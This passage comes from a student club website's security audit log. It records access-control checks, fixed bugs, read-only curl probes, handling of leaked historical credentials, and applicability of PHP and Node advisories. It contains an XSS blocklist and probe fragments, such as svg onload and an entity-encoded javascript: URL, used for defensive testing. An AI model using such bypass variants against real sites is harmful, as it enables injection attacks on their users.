| Tied to a user | `payload.uid !== user.id` mismatch → token rejected |
| No enumeration | `forgot-password` returns identical `ok:true` whether or not the email exists |
| Old OTP | Cleared immediately after the token is issued (no replay) |

### 20.4 JWT handling — PASS (not applicable)

- The app uses opaque session cookies, not JWTs. Logout blacklists the session by deleting the token row. There is no JWT signing secret to manage.

### 20.5 Password hashing — PASS

- `hashPassword()` = `s1$<16-byte-salt>$<sha256(salt + ':' + pw)>`. Salted and single-round (not memory-hard). Acceptable but flagged for future argon2/bcrypt upgrade.
- Passwords are never stored, logged, returned in a response, or sent to a third party.
- `change-password`, `verify-password`, `delete-confirm`, and `export-confirm` all server-verify the password; `requireDeletePassword` etc. re-fetch the hash from D1.

### 20.6 Transaction ID / payment logic — PASS

- No Stripe/Razorpay webhook exists. Fees are offline bookkeeping (bKash/Nagad/cash) captured by a human admin tick (`pay_confirmed = 1`). Verified single-use/trx/rejection flows are in place; no price tampering is possible because the server re-derives `payment_fee` from the stored event config and sets `payment_status` server-side.

### 20.7 Input handling — PASS

- **SQL injection:** zero — every query is a parameterised prepared statement.
- **XSS:** server side clean (`escHtml`, `csvEsc`, `esc()`). One unescaped client sink (`joinnow.html:874`, `err.message` into `innerHTML`) aliased to the existing `esc()`.
- **File uploads:** magic-byte validated, size capped at 15MB (10MB for certs), SVG rejected, `members/` admin-only, token-gated verify-photo, no execution.

### 20.8 Internal exposure — PASS

- No DB admin panel, `.env`, `.git`, Swagger/OpenAPI, or health endpoint. Error bodies are generic. `GET /api/admin/email/status` returns only connection health + config, admin-only.

### 20.9 Feature abuse rate limits — PASS

No public signup (admin-created, email-gated to `@ndub.edu.bd`). No promo/referral system. Spam, storage, DDoS, and message limits are all rate-limited as documented.

---

## 21. Pre-deployment security checklist (2026-10-04)

- **1. Environment variables — PASS (one fix applied):** all critical vars required; missing `GMAIL_ENCRYPTION_KEY` now logs a loud error instead of silently falling back to a dev key; missing Gmail client id/secret → clear error; missing VAPID → 503; `clientIp()` trusts `CF-Connecting-IP` then `X-Forwarded-For`; `publicBaseUrl` falls back to request origin.
- **2. Debug code — PASS:** the only TODO/FIXME in functions is a comment anchor, not a security TODO/FIXME; no test/backdoor/seed endpoints (only auth-gated admin test tools); remaining `console.log` in `webpush.js` are lifecycle/ops logs with no PII.
- **3. Error handling — PASS:** generic client message via `err()`; real error → server log (tied to correlation id).
- **4. Security headers — PASS:** HSTS (1y, includeSubDomains) + nosniff + CSP + X-Frame-Options on every API response; `_headers` adds strict CSP + HSTS for static assets.
- **5. Rate limiting — PASS:** login 5/min, forgot-password 3/hour, verify-reset-otp 20/hour, reset-password 5/10min, verify 300/10min, rsvp 30/hour, contact 10/hour.
- **6. CORS — PASS:** allowlist only (real domain + preview + localhost).
- **7. Database security — PASS:** D1/R2 are managed Cloudflare services via Workers bindings.

---

## 22. Attacker simulation — breach walkthrough (2026-10-04)

Verified by reading the code (no live exploitation against production):

| Assumption | Verified |
|---|---|
| Auth | opaque `ndubcc_session` cookie → `sessions JOIN users` in D1; never trusts a client-supplied id or role |
| Payment | offline cash bookkeeping only; human admin tick; no Stripe/Razorpay webhook |
| Storage | D1 + private R2; only `members/` is non-public |

**Every user-ID-bearing route was checked** (users, committee, membership list + idcard + verification + delete + export, events + rsvps, certificates, messages, file proxy, verify photo). Ownership is enforced server-side; tickets, roles, and ids are never client-authorised.

**Login bypass:** none. No unauthenticated route returns data; expired/malformed tokens → 401; no default admin accounts (email-gated to `@ndub.edu.bd`, super admin must create them).
**Privilege escalation:** none — the session user's role comes only from D1; `execGate` + password gates are enforced on every endpoint.
**Feature abuse:** spam (10/hour), storage (15MB cap), DDoS (no read-DDoS limit by design), and no promo/referral system.
**Content injection:** SQL injection — none; XSS — one cosmetic sink (`joinnow.html:874`) aliased to `esc()`; file names never rendered.
**Business logic:** no promo/referral logic exists; offline bookkeeping cannot be toggled negatively or stacked; paid state is server-set.

### 22.1 Manual test checklist (2026-10-04)

- `node --check` each functions/lib/api file → syntax OK.
- `curl -X POST <api>` unauthenticated → 401/403, no data.
- Change `?id=` on any route → 401, never another user's data.
- POST a forged `{ "role": "super_admin" }` to any route → rejected server-side.
- Rate-limit buckets hit → 429; normal users still work.
- `?id=abc` on `committee` / `events` / `membership` routes → 400 (not 500).
- All `/api/admin/*` without cookie → 401.
- Login with wrong password → 401; rate limit → 429.
- Reset-password with an old/wrong token → generic 400, no new password.
- Email-field XSS probe in joinnow/membership forms → escaped.
- Pay a negative amount in a test member row → rejected by server re-derivation.
- Upload a `.svg` or an executable-looking file → rejected.
- Call `/api/admin/errors`, `/api/admin/debug`, `/api/admin/seed`, `/api/admin/.env`, `/api/admin/security-log` (non-super) → 401/403.
- Switch the `Od` (Sync Gateway) sync URL to an arbitrary endpoint → blocked by syncer only.

### 22.2 Attack results (2026-10-04)

| # | Attack | Result |
|---|---|---|
| 1 | Data access via ID manipulation | **BLOCKED** — no IDOR; ownership enforced server-side |
| 2 | Login bypass / expired/malformed tokens | **BLOCKED** — 401 on all data routes; old tokens cleared |
| 3 | Privilege escalation via role | **BLOCKED** — session-cookie role only, server-side |
| 4 | Mass account creation / spam / storage fill / DDoS / promo abuse | **CONTROLLED** — rate limits; no signup; no promo system |
| 5 | Content injection / SQL injection / XSS | **BLOCKED** — parameterised SQL; `esc()` everywhere; one cosmetic sink aliased |
| 6 | Internal exposure (DB panel, env, `.git`, Swagger, health) | **NONE EXPOSED** |
| 7 | Payment logic abuse (negative amounts, stack discounts, free-trial restart) | **NOT POSSIBLE** — offline bookkeeping, human-verified |
| 8 | Session fixation / CSRF | **BLOCKED** — no client-supplied session token; `SameSite=Lax` |

---

## 23. Residual notes

- Salted SHA-256 is single-round and not memory-hard; upgrade to argon2/bcrypt when a Workers-friendly KDF is available.
- Since no JWT is used, there is no signing-secret expiry to manage — but consider banning sessions from the browser `localStorage` (there are none) and adding a `session_revoked_at` column if a hard logout is needed.

---

## 24. Final Security & Performance Audit (2026-10-09)

> **Source:** `docs/security-audit-10-10-26.md` (audit date 2026-10-09). Full-site final pass over the complete deployed inventory: all previously documented SEC-nnn controls re-checked **unchanged**, with four user-facing bugs, two data-hygiene bugs, three per-request performance issues and one flow-pollution bug found and **fixed**. Sections that would duplicate §16/§21/§22 are condensed to the deltas; nothing was dropped.

### 24.1 Systems covered (18, all ✅)
Admin auth (password + Google sign-in + session cookies) · passwordless activation + email-OTP reset · Executive RBAC (28 permission keys, `execGate`) · security audit log (SEC-015) + rate limiter (SEC-006) · membership applications + batch/program normalization · approval, offline fees, ID-card generation & QR verification · member self-service data deletion · graduated-member cleanup cron · events, gallery, RSVP (member + guest) · door check-in scanner · payment capture, TrxID duplicate-fraud guard, refunds · Gmail API email system · certificate generator · committee + committee/bulk ID cards · contact messages inbox + admin web-push · dashboard analytics (`/api/admin/stats`) · PWA/cache layer (public + admin service workers, `_headers`, `_middleware.js`) · public R2 file proxy + SEC-001 hard-block.

### 24.2 Bugs found and fixed (audit of 2026-10-09)
| ID | Severity | Finding | Fix |
|---|---|---|---|
| BUG-A | crash / 500 | `POST /api/membership/me/delete-request` threw `ReferenceError` (undefined `subject, html, text`) AFTER the OTP send — crashed every request and left a poisoned pending `email_log` row whose unique partial index then permanently failed all later deletes with "another send is already in progress" | use the real returned `msg.subject/html/text`; the poison row clears in the same try/catch |
| BUG-B | race | `POST /api/admin/forgot-password` executed the `UPDATE users SET reset_otp_hash = ?` statement **twice** — a skipped send (duplicate-request race) overwrote the stored OTP with a code whose email never went out (member locked out); a mid-flight crash could persist the OTP before the email | duplicate UPDATE removed — the persist runs only after the send succeeds |
| BUG-C | crash | RSVP booking with custom registration questions referenced the undeclared `rsvpRowId` → `ReferenceError` after the RSVP row was already INSERTed (booking saved with unanswered questions; the member saw "Something went wrong" and typically retried) | `rsvpRow` is loaded right after the INSERT / re-register; `rsvpRowId` / `newRsvpId` derived from it |
| BUG-D | perf | `POST /api/events/<slug>/rsvp` ran the same capacity `COUNT(*)` twice (gate + "#N of M" message) — a redundant D1 round-trip on the site's hottest public form | compute once, reuse for the gate, +1 for the newly created row in the reply |
| BUG-E | perf | door check-in did INSERT → await → COUNT → await (occasionally + UPDATE `events`) — 2–3 sequential round-trips per scan | INSERT + count travel in one `db.batch()`; the capacity count is reused for walk-ins (~30–80 ms faster per scan) |
| BUG-F | race | re-registration after cancellation did UPDATE row → DELETE email-log in two statements; a crash between left a stale email_log silently skipping the new booking's confirmation email | both statements moved into a single atomic `db.batch()` |
| BUG-G | data hygiene | guest RSVP stored free-text "Program" (e.g. `"cse"`, `"Computer Science and Engineering"`) and raw batch verbatim into `event_rsvps` and the CSV exports | guest rows are canonicalized server-side: program = `"B.Sc. in CSE"` + `normalizeBatch()` (the same normalizer as joinnow and `POST /api/membership`), so front-end bypass cannot produce ragged data |
| BUG-H | pollution | during the fix pass a patch landed against the wrong handler; removed before final verification | final router state confirmed by `node --check` + the live smoke tests in §24.6 |

### 24.3 Slow-response diagnosis (what made the app occasionally feel slow)
| Cause | Finding |
|---|---|
| D1 schema auto-heal on every request | Already fixed pre-audit (memoized per isolate + one batch) ✅ |
| email_log pruning on every request | Already throttled to hourly ✅ |
| Duplicate capacity COUNT on the booking form | **Fixed now (BUG-D)** |
| Sequential INSERT→COUNT on the door scanner | **Fixed now (BUG-E)** |
| `last_seen_at` write on every authenticated request | Already throttled to 1/min/admin via atomic WHERE guard ✅ |
| Rate-limiter stale-row cleanup | ~2% of calls, `waitUntil` fire-and-forget ✅ |
| Static-asset caching | Already correct: immutable CDN caching, SWR for assets, HTML excluded, admin JS no-store ✅ |
| Gzip / Brotli | Cloudflare Pages compresses automatically — nothing to fix in the repo |
| Email sends blocking a request | Password-reset & OTP sends block by necessity (D1 write only after successful send), bounded by `sendTemplatedEmail`; everything else is `waitUntil`-backgrounded — accepted |
| Large CSV / member-list renders | Bounded by status filter + indexed `membership(status)`; heavy JOIN patterns fine at club scale — no change |
| Cold-start isolate spin-up (the "sometimes slow" feel) | Not addressable in code; memoized healing already minimizes per-cold-start work |

### 24.4 Residual risks (re-affirmed/new, audit 2026-10-09)
1. **Historical salted SHA-256 password hashing** (`s1$salt$sha256(salt:pw)`) — replaced in current repository code by PBKDF2-SHA-256 with legacy migration (§31); production deployment is unverified.
2. **Spreadsheet formula neutralization** covers `= + - @` / tab / CR in membership CSV/XLSX and RSVP CSV exports; CSV uses a `'` prefix, while XLSX stores neutralized cells as text. Exotic variants (e.g. leading-space `=` cells) are not spreadsheet-exploitable today but worth re-testing after LibreOffice/Excel upgrades. *(SEC-008 hardening note — added to §5 as CSV-H)*
3. **Web-push VAPID** lives in env; a leaked subscriber `p256dh/auth` can only ever target that one subscriber — accepted.
4. **D1 self-join RSVP aggregations** — fine at current sizes; nightly pre-aggregation only beyond ~10 k events. *(added to §5 as D1-P)*

### 24.5 Controls re-verified unchanged (2026-10-09)
Sessions (48-char tokens, HttpOnly + Secure + SameSite=Lax, expiry sweep, all sessions revoked on password reset/change, account-status enforced per request); Google sign-in RS256 JWKS (24 h cache, aud/iss/exp/email_verified); Executive RBAC deny-by-default with straight-from-D1 permission sets (immediate revocation) and **no breakouts**; IDOR scoping on every RSVP/certificate/message id (certificate recipients always derived from D1, never the body); CSV apostrophe-prefixing plus XLSX formula-value neutralization; magic-byte upload validation; secrets AES-GCM-encrypted; rate limits re-confirmed as **login 5/1min + 20/10min, forgot-password 3/hour IP + 60 s per account, OTP verify 20/hour IP with 6-wrong-burns, activate/reset/delete/delete-request 5/10min, contact 10/hour, membership 20/hour, RSVP 30/hour, verify 300/10min**; own-password confirmations on event/highlight/RSVP-purge/admin-delete/certificate deletes + executive re-confirmation on rejects/refunds/exports; middleware hard-block (SEC-001); CORS allowlist (SEC-002 mitigation); generic 500 + correlation id.

### 24.6 Verification performed (2026-10-09)

- [x] `node --check functions/api/[[path]].js` → SYNTAX_OK
- [x] live `GET /api/admin/config` → 200  
- [x] live `POST /api/membership/next-club-id` (`cse 20`, `fall-22`) → `CC22262001005` 
- [x] `wrangler pages dev` boot + D1 binding  
- [x] BUG-D/BUG-E batch semantics validated against D1 batch-result behavior 
- [x] local `schema.sql` applies cleanly 
- [x] regression sweep of SEC-nnn rate limits / RBAC gates unchanged 

**Deployment note (2026-10-09):** `migrations/2026-10-09-batch-program-normalization.sql` still required a one-time `npx wrangler d1 execute DB --file migrations/2026-10-09-batch-program-normalization.sql --remote` apply.

---

## 25. Change-focused Security Audit (2026-10-13)

> **Source:** `docs/security-audit-2026-10-13.md`. Confirmation audit of the session's delivered changes (contact-injection guard, messages-inbox markdown/HTML preview, admin boot resilience). Duplicates of existing §5/§16/§18/§21 items are referenced rather than repeated. Verdict: **PASS**.

### 25.1 Contact-form HTML-injection guard (server side — `functions/api/[[path]].js`)
New `DANGEROUS_HTML_RE` blocklist rejects `<script>/<style>/<iframe>/<frame(set)>/<object>/<embed>/<applet>/<meta>/<link>/<base>/<form>/<template>/<svg>/<math>` tags, every event-handler attribute (`on\w+=`), and `javascript:` / `data:text/html` URLs — tested against the **message body and subject** BEFORE rate limiting and before the `INSERT INTO contact_messages`, so injected content never lands in the inbox. Placement and behavior asserted by an automated harness (2026-10-13, `EXIT=0`): 16/16 dangerous patterns blocked (incl. mixed-case `JaVaScRiPt:`, `<svg onload=…>`, `<math href=javascript:…>`), 0 false positives on benign inputs (`"<3"`, markdown, `a<b` comparisons, mailto links, quoted code samples). Plain text, Markdown and basic tags (`<b>`, `<i>`, `<a href=https://…>`) still pass.

### 25.2 Admin messages inbox rendering — layered defense (`admin/messages.html`)
1. **Markdown view** — the body is HTML-escaped FIRST (`escMD`); raw HTML can never reach the page DOM as markup; only http(s)/mailto/tel links pass.
2. **Allow-list sanitizer** — all attributes stripped; only a validated `href` (`https?:|mailto:`, entity-decoded first so `java&#115;cript:` cannot slip past) on `<a>` and an http(s)-only `src` on `<img>` survive; `<script>/<style>/<iframe>/…` tags and their content are dropped.
3. **Sandboxed iframe** — sanitized output renders only inside `sandbox="allow-popups allow-popups-to-escape-sandbox"` (no scripts, no same-origin), so a sanitizer miss cannot execute anything in an admin session; the preview document is attached via the `iframe.srcdoc` property, never an HTML attribute built from untrusted text.

Surrounding UI escaping (subject, name, e-mail, dates) unchanged; the preview toggle handles numeric message IDs only — no new injection sinks.

### 25.3 Admin boot-resilience changes — security review
| Change | Security assessment |
|---|---|
| `api()` 15 s timeout + single auto-retry | Retries restricted to idempotent **GET**; mutating POST/DELETE/PATCH never replayed; 401 session-expiry redirect preserved. No new trust surface. |
| Watchdog banner (`admin-pwa.js`) | Static strings only — no interpolation, no sink; *Fix & reload* unregisters this admin's SW and clears version-scoped caches (always safe). |
| `offlineHint(url)` (`admin-sw.js`) | Interpolates `url.pathname`; the URL parser cannot emit raw `< > "` in a pathname, so the hint cannot be XSS'd into service-worker context. `503` + `Cache-Control: no-store`. |
| SW caches | `/api/*` still never cached or intercepted; cache names rotate per deployment `VERSION`. |
| `admin.js?v=20261013a` across all 12 admin pages | Forced re-validation defeats stale-asset mixes (exactly one version string in use — verified). |
| `dashboard.html` `.catch(bootFailed)` | Replaces the previous raw `innerHTML` wipe; `bootFailed()` escapes the message. |

### 25.4 Verdict and follow-ups (2026-10-13)
**PASS** — changes are security-neutral or security-positive; no new endpoints, permissions, or auth paths; rate limiting, bot trap and push redaction from the 2026-10-10 audit untouched. Follow-ups tracked in §15: optional server-side tag whitelist (§25.1) and a deployed end-to-end smoke test (offline harnesses only so far).

---

## 26. Active security reassessment (2026-10-14)

**Assessment type:** authorized, low-volume, non-destructive active testing plus current-code and Git-history review. **Target:** `https://ndubcc.pages.dev` and the current repository. No credentials, data-changing submissions, uploads, destructive actions, brute-force attempts, or load tests were used. This section supersedes conflicting historical status summaries above.

### 26.1 Production probes and confirmed controls

| Test | Result | Evidence / interpretation |
|---|---|---|
| Public site and feeds | PASS | `/` and `/api/public/events`, `/committee`, `/highlights` returned 200. Current sample sizes: 2 events, 13 committee records, 2 highlights. |
| Public payload minimization | PASS (sampled) | Sample rows did not include `password_hash`, `created_by`, `student_id`, `guardian_contact`, or reset-token fields. Public event data intentionally includes visible event/payment details and R2 media keys used by the site. |
| Admin API without cookie | PASS | `GET /api/admin/me` and `/api/admin/users` returned 401 on successful probes. A later Cloudflare edge response was 404/403; see limitations. |
| Private member media | PASS | Three normal/encoded path variants under `/api/files/members/...` returned 401 without a session. |
| Internal deployment files | PASS | `/wrangler.toml`, `/schema.sql`, `/seed-admins.sql`, and `/.git/config` returned 404. |
| CORS preflight | PASS for external origins | Production origin received the expected allow-origin + credentials headers. `https://evil.example` and `Origin: null` received 204 with no `Access-Control-Allow-*` headers. A single-label `*.ndubcc.pages.dev` preview origin is allowed with credentials (tracked as CORS-PREVIEW-01). |
| Security headers | PASS on sampled homepage/API responses | HSTS, CSP, `X-Frame-Options: DENY`, `X-Content-Type-Options: nosniff`, Referrer-Policy, and Permissions-Policy were observed. Admin HTML redirect was checked at the redirect response, not after-following the redirect. |
| Safe input-validation canaries | PASS | Empty JSON POSTs to `/api/membership` and `/api/contact` returned 400 before any write; no valid application or contact record was submitted. |

**Reproduction commands (read-only unless stated):**

```sh
curl -i https://ndubcc.pages.dev/api/admin/me
curl -i https://ndubcc.pages.dev/api/files/members/nonexistent/photo.png
curl -i https://ndubcc.pages.dev/wrangler.toml
curl -i -X OPTIONS -H 'Origin: https://evil.example' \
  -H 'Access-Control-Request-Method: POST' https://ndubcc.pages.dev/api/admin/me
```

### 26.2 Findings and actions (as assessed 2026-10-14)

1. **HIST-SECRET-01 — Historical Google OAuth client secret (MEDIUM; rotation unverified).** Read-only inspection confirmed that commits `1d4ad63a` (2026-09-30, `Computer-Club/.google-cred.json`) and `304ee729` (2026-10-02, `.temp/.google-cred.json`) each contain a non-empty web-client `client_secret`; the values are identical. Both commits are ancestors of the current branch, so the credential remains recoverable from reachable Git history even though both files are absent from the current tracked tree. Current tracked runtime/config sources contain no credential-shaped secret beyond obvious placeholders in example env files. Repository evidence cannot show whether this credential is still active, revoked, rotated, or installed in Cloudflare. **Operator actions:** identify the matching OAuth client by its public client ID in Google Cloud Console (never paste or publish the secret); inspect client usage and authorized origins/redirect URIs; revoke/rotate the exposed client secret; if Gmail API still uses this client, update `GMAIL_OAUTH_CLIENT_SECRET` in Cloudflare Pages secrets and local ignored `.dev.vars`, then test the Gmail connect/send flow. Do not put the replacement in Git. A client ID is not a secret and may be exposed to the browser by design. No sensitive value is reproduced here.
2. **HIST-KEY-01 — Historical Google Maps browser API key (LOW/configuration; status unverified).** Read-only inspection confirmed one key-shaped value in `Templates/unica-master/contact.html` at commit `3ec164e8` (2025-06-10), in a Google Maps JavaScript API URL. That template is absent from the current tracked tree. This is a browser key, not a server secret, but it remains publicly recoverable from Git history and may be valid. **Operator actions:** locate the key in Google Cloud Console and check whether it is active; review Maps API usage/billing/quotas and referrer metrics; restrict it to the actual production and required development HTTP referrers and only the required Maps APIs; set quotas/budget alerts; rotate or disable it if its use is unexpected or it cannot be adequately restricted. Current source has no Google Maps API URL, so do not reintroduce the historical key. Local repository inspection cannot confirm current key state or provider-side restrictions. No key value is reproduced here.
3. **SEC-005 — Fast password hash (MEDIUM, status as of 2026-10-14).** At that assessment `hashPassword()` used a random 16-byte salt and one SHA-256 round (`s1$…`). The current repository now uses PBKDF2-SHA-256 with 310,000 iterations and upgrades valid legacy hashes at login; see §31. Production deployment was not verified.
4. **SEC-003 — Membership email ownership not verified server-side (HIGH, historical; remediated in repository code 2026-10-22).** This 2026-10-14 production/code assessment found the old endpoint accepted an NDUB-shaped email without a server-verified Google ID token or email OTP; its blank, non-writing POST returned 400 and created no application. The current repository now verifies the Google ID-token signature and claims and requires the verified NDUB email to equal the submitted email. Focused local tests passed for valid and rejected credentials. No production request or deployment verification was performed; keep the finding closed for repository code, but deployment status remains unknown.
5. **CORS-PREVIEW-01 — Credentialed CORS trusted Pages preview origins (LOW, status as of 2026-10-14).** The earlier code allowed `https://<label>.ndubcc.pages.dev` with credentials. The current repository allowlist no longer includes preview subdomains; only `https://ndubcc.pages.dev` and the two explicit localhost origins receive CORS headers. This code change has not been verified in production. The prior read-only probes and same-site analysis remain historical evidence; no authenticated exploit was attempted.
6. **RATE-FAILOPEN-01 — Limiter failure behavior (LOW, status as of 2026-10-14).** The earlier `rateLimited()` returned false when D1 failed. The current repository now returns true in the catch path, so protected endpoints deny requests when limiter storage is unavailable. This improves abuse resistance but can reduce authentication/public-write availability during D1 outages; production deployment and D1-outage behavior were not tested.

### 26.3 Historical findings now remediated in current code

- **SEC-002 CORS reflection:** current code uses an origin allowlist. External origin and `null` preflights returned no ACAO header. Preview subdomain breadth remains separately tracked above.
- **SEC-008 spreadsheet formula injection:** current membership CSV and XLSX exports neutralize values beginning with `=`, `+`, `-`, `@`, tab, or CR; the RSVP CSV export applies the same protection. Exotic spreadsheet parsing behavior remains a low-priority compatibility hardening item, not the old unmitigated condition.
- **SEC-009 raw exception disclosure:** current top-level catch returns a generic message; errors remain in server logs with a correlation ID.
- **SEC-001 internal file exposure:** current middleware blocks the tested internal files (404).
- **Admin auth / private file access:** unauthenticated probes received 401 when the application response was reachable; no bypass was found.

### 26.4 Secret scan and verification record

- `gitleaks git --redact=100 --no-banner`: **exit 1; 9 historical detections**. Review identified two repeated `FRAMING_CACHE_KEY` matches as false positives, one Google OAuth credential file duplicated in history, and one historical Maps API key. The OAuth secret and Maps key values are intentionally omitted. The currently tracked versions of those credential files are absent. A working-tree-only scan also sees ignored local `.dev.vars`; that local file is not tracked and must remain private.
- `node --check` passed for `functions/api/[[path]].js`, `functions/_middleware.js`, and `functions/lib/{webpush,gmail,cleanup}.js`.
- Production authorization/asset tests were low-volume. During the audit, some repeated HTTP requests intermittently received Cloudflare 403/404 edge responses rather than application responses; successful responses with `cf-ray` confirmed normal routing for the other probes. No mobile-carrier path or authenticated admin behavior was tested.

### 26.5 Scope limitations (2026-10-14 assessment)

No admin credentials, Google Cloud/Cloudflare dashboard, D1 console, or R2 console were available. Therefore authenticated authorization/RBAC workflows, current OAuth-secret validity/rotation, API-key restrictions/usage, WAF/rate-limit settings, stored data, and production deployment of the later SEC-003 fix were not verified. No destructive or state-changing attack was attempted. **Overall:** no unauthenticated admin or private-media bypass was found in the 2026-10-14 probes; SEC-003 is remediated in current repository code but its production status is unknown; historical credential exposure should be treated as real until rotated/verified.

---

### 27. Repository-code status update — SEC-003 (2026-10-22)

The membership identity gap described in the historical SEC-003 finding is **remediated in the current repository code**:

- `Computer-Club/joinnow.html` retains the Google credential returned by Google Identity Services and submits it as `credential` with the membership application. Browser-side JWT decoding is used only for display/UX, not as proof.
- `Computer-Club/functions/lib/google-credential.js` verifies RS256 signatures against Google JWKS and checks the configured `GOOGLE_CLIENT_ID` audience, trusted issuer, expiry, and `email_verified === true`.
- `POST /api/membership` requires a verified Google email in an allowed NDUB domain and exact match with the submitted application email. Missing, malformed, tampered, expired, wrong-audience/issuer, unverified, non-NDUB, and mismatched-email credentials are rejected before duplicate checks, uploads, or database insertion.
- The ID token is used only for request-time verification; it is not written to the membership row or logged.
- Focused local tests (`node tests/test-membership-google-credential.mjs`) passed, including cryptographically signed test tokens and invalid-claim cases. Related join-page upload checks also passed.

**Status/limitations:** SEC-003 is closed for the code in this repository. `GOOGLE_CLIENT_ID` must be configured to match the client ID used by Join Now. This review did not verify a live Google token, Google Cloud configuration, or whether this patch has been deployed to Cloudflare Pages; production status therefore remains unconfirmed. The historical finding above and in §26 is retained for audit traceability; this §27 update is authoritative for current repository code.

---

### 28. PHP2Shell and Node.js October 2026 security releases — runtime applicability (2026-10-23)

**Question:** whether the PHP and Node.js emergency security advisories published 2026-10-21 leave this website exposed, and what repository evidence supports the conclusion.

**Executive result:** no affected PHP or Node.js application runtime was identified in the tracked deployment. The site is a Cloudflare Pages static site with Pages Functions and separate Cloudflare Workers; its production server-side JavaScript runs on Cloudflare's `workerd` runtime, not a self-managed Node.js server. The deployment configuration does not opt into `nodejs_compat`. The build/test toolchain is explicitly pinned to Node.js **24.22.1**, the exact patched LTS release from the October 21 Node.js security bulletin. One tracked PHP-named file was an unused legacy include under a public static-assets directory; it was deleted so it cannot be distributed as a public asset. No PHP interpreter, PHP application, Composer manifest/lockfile, PHP configuration, or container hosting setup is present in the repository.

This establishes repository/configuration scope and patch status; it is **not** proof about unrelated Cloudflare/registrar/account infrastructure or any separately managed hosting that may point at the domain. No live production exploit or traffic was sent, and this check does not confirm what code is currently deployed.

#### 28.1 Advisories reviewed

| Ecosystem | Advisory / affected area | Fixed versions relevant here |
|---|---|---|
| PHP core | PHP CVE-2026-109618 (request setup interrupted on out-of-memory) and CVE-2026-109619 (stale request-owned global state): unauthenticated RCE on PHP web-serving deployments | PHP 8.5.12, 8.4.27, 8.3.36, or 8.2.35; vendor backports must be verified for vendor packages |
| Node.js | Node.js October 21 security release, including high-severity Brotli decoder out-of-bounds write / possible RCE CVE-2026-111497, along with DNS, TLS, HTTP Agent, crypto, and Permission Model issues | Node.js 22.23.4, 24.22.1, or 26.12.1 |

The Node.js advisory's Brotli issue affects callers that process hostile Brotli input with the vulnerable Node.js built-in decoder. No production Node server using `node:zlib`/Brotli was found in the application code. Cloudflare's managed `workerd` runtime is a distinct platform runtime, but its internal implementation was not audited here. Keeping the declared local/CI Node version at the patched release is still important for any scripts or tooling that run here.

#### 28.2 Repository evidence and changes

| Check | Evidence / result |
|---|---|
| Production architecture | `Computer-Club/wrangler.toml` declares `pages_build_output_dir = "."`; production API entrypoints are Pages Functions under `Computer-Club/functions/`. The scheduled cleanup and realtime services are Cloudflare Workers in `workers/`. No Node server entry point, Node Docker image, `nodejs_compat` flag, or Node server hosting configuration is present. |
| Node runtime pin | `.nvmrc` is `24.22.1`; `package.json` and the root package-lock declare the minimum supported Node as `>=24.22.1`. This release is listed by the upstream Node.js release page as the 2026-10-21 security release and includes CVE-2026-111497 and the 24.x fixes listed above. No version increase was necessary: the tracked pin was already patched. |
| Dependency inventory | The lockfile lists one direct tool dependency, `playwright-core@1.64.1` (`engines.node >=20`), with no other locked npm packages. `npm audit` was attempted but timed out in this environment, so no dependency advisory result is available. This is an **unverified dependency status**, not a clean audit result. |
| PHP runtime inventory | The only tracked `*.php` file was `Computer-Club/assets/lib/waypoints/links.php`, a 5-line legacy PHP array snippet. It was unused (no references to this file; HTML pages load `waypoints.min.js` directly) and sat under the public static asset tree (`pages_build_output_dir = "."`, `_headers` assigns `/assets/lib/*` a long cache lifetime). It was deleted, removing this unnecessary PHP source from static public output. There are no other tracked PHP files, `composer.json`/`composer.lock`, `php.ini`/`.user.ini`, or PHP deployment manifests. |
| Runtime probe | The audit container used Node `v20.19.2` and had no PHP interpreter; this local tool runtime is **not** the project's declared runtime or proof of production. The Node patch status is established from `.nvmrc` + upstream release evidence, not by running `node --version` in the container. |

**Removed file:** `Computer-Club/assets/lib/waypoints/links.php`. The PHP shim has no callers and the Waypoints JavaScript asset remains intact. No live PHP configuration patch was appropriate: the repository contains no PHP web runtime to configure or upgrade.

#### 28.3 Verification performed and limitations

- Confirmed official PHP 2026 release archive: PHP versions above patch the two RCEs; PHP 8.1 and older no longer receive upstream updates (vendor backports may vary).
- Confirmed official Node.js October 21 security bulletin and the v24.22.1 LTS release notes, which explicitly classify v24.22.1 as a security release and include CVE-2026-111497 plus the 24.x DNS/TLS/HTTP/crypto/permission fixes.
- Audited tracked runtime manifests, Pages/Worker configuration, PHP files and references, Composer/PHP configuration, and production code for affected Node Brotli API calls.
- **Not verified:** production deployment/version, Cloudflare account/runtime internals, custom-domain origin infrastructure, external providers or other repositories; live PHP/Node runtime inventory outside this repo; registry-backed `npm audit` (timed out); npm dependency vulnerability status.
- No exploit payloads were sent and no attack simulation was performed.

#### 28.4 Operational conclusion

For the repository's documented Cloudflare Pages/Workers application, these particular PHP-core vulnerabilities do not have an in-scope PHP runtime to exploit, and the Node-based build/test runtime pin already matches the fixed Node.js 24.22.1 release. The unused PHP asset was removed as additional exposure reduction. Do not interpret this as a guarantee that the public domain, Cloudflare account, third-party integrations, or any separate origin/hosting account is uncompromised. Confirm the Pages project and all account/domain origin settings are the intended Cloudflare deployment, keep CI/developer Node installations on supported security releases, and inventory any independently hosted PHP or Node systems before declaring organization-wide remediation complete.

**References (official/primary):**

1. [PHP 2026 release archive — 2026-10-21 security release](https://www.php.net/archive/2026.php#2026-10-21-5)
2. [Node.js — Wednesday, October 21, 2026 Security Releases](https://nodejs.org/en/blog/vulnerability/october-2026-security-releases)
3. [Node.js v24.22.1 LTS release notes](https://nodejs.org/en/blog/release/v24.22.1)
4. [CISA — Critical Vulnerabilities in PHP Require Immediate Patching](https://www.cisa.gov/news-events/alerts/2026/10/21/critical-vulnerabilities-php-require-immediate-patching)
5. [Cloudflare Workers — JavaScript and web standards](https://developers.cloudflare.com/workers/runtime-apis/web-standards/) (Workers runtime overview)

---

### 29. Public deployment and custom-domain origin verification (2026-10-23)

**Intended public Pages host:** `https://ndubcc.pages.dev`, as declared by `PUBLIC_BASE_URL` in `Computer-Club/wrangler.toml` and linked in the repository README. `docs/13-Domain-Setup.md` describes `computerclub.ndub.edu.bd` only as an example hostname for a future, administrator-approved setup; it explicitly says the guide does not change DNS or the live site.

**Read-only public observations:**

| Probe | Result | What it establishes |
|---|---|---|
| `https://ndubcc.pages.dev/` | HTTPS fetch succeeded; HTTP 200; page title/content identify NDUB Computer Club | The expected public hostname is live and serving the expected site. |
| DNS lookup for `ndubcc.pages.dev` from this environment | Resolved to Cloudflare anycast addresses | Consistent with the Pages hostname; DNS resolution alone does not prove which Cloudflare account owns it. |
| `https://ndubcc.pages.dev/api/public/events` | HTTP 200 JSON with event records | A live API route is responding on the Pages hostname. |
